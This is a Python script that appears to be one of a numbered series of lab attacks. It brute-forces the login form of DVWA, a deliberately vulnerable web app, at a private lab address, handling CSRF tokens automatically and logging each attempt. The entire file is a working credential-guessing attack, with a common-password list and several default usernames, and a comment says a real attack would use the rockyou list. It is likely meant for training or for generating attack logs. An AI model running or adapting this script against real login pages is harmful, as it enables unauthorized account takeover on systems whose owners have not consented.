#!/usr/bin/env python3
# 6. Password Attack - HTTP brute force against DVWA login
# Handles CSRF tokens automatically (hydra can't easily do this)
import urllib.request
import urllib.parse
import re
import time
from datetime import datetime

TARGET = "http://172.30.0.20"
LOG_FILE = "/tmp/attack_logs/password.log"

# Small password list for testing (would use rockyou in real attack)
PASSWORD_LIST = [
    "password", "admin", "123456", "admin123", "letmein",
    "qwerty", "password1", "dragon", "12345678", "iloveyou",
    "monkey", "football", "shadow", "master", "trustno1",
    "welcome", "princess", "sunshine", "654321", "passw0rd",
]

def log(msg):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"[{ts}] {msg}"
    with open(LOG_FILE, "a") as f:
        f.write(line + "\n")
    print(line, flush=True)

def try_login(username, password):
    cj = urllib.request.HTTPCookieProcessor()
    opener = urllib.request.build_opener(cj)
    
    # Get login page + CSRF token
    resp = opener.open(f"{TARGET}/login.php")
    body = resp.read().decode(errors='ignore')
    token_match = re.search(r"user_token.*?value='([^']+)'", body)
    token = token_match.group(1) if token_match else ""
    
    # Attempt login
    data = urllib.parse.urlencode({
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": token,
    }).encode()
    
    resp = opener.open(f"{TARGET}/login.php", data=data)
    body = resp.read().decode(errors='ignore')
    
    # Check if login succeeded (no redirect to login.php)
    success = "Login failed" not in body and "index.php" in body
    return success, resp.status

log("START password attack (brute force)")

attempts = 0
for password in PASSWORD_LIST:
    success, code = try_login("admin", password)
    attempts += 1
    result = "SUCCESS" if success else "FAILED"
    log(f"Attempt #{attempts}: admin:{'*'*len(password)} -> {result} (HTTP {code})")
    time.sleep(0.3)

for username in ["root", "user", "test", "dvwa"]:
    success, code = try_login(username, "password")
    attempts += 1
    result = "SUCCESS" if success else "FAILED"
    log(f"Attempt #{attempts}: {username}:password -> {result} (HTTP {code})")
    time.sleep(0.3)

log(f"END password attack: {attempts} attempts")
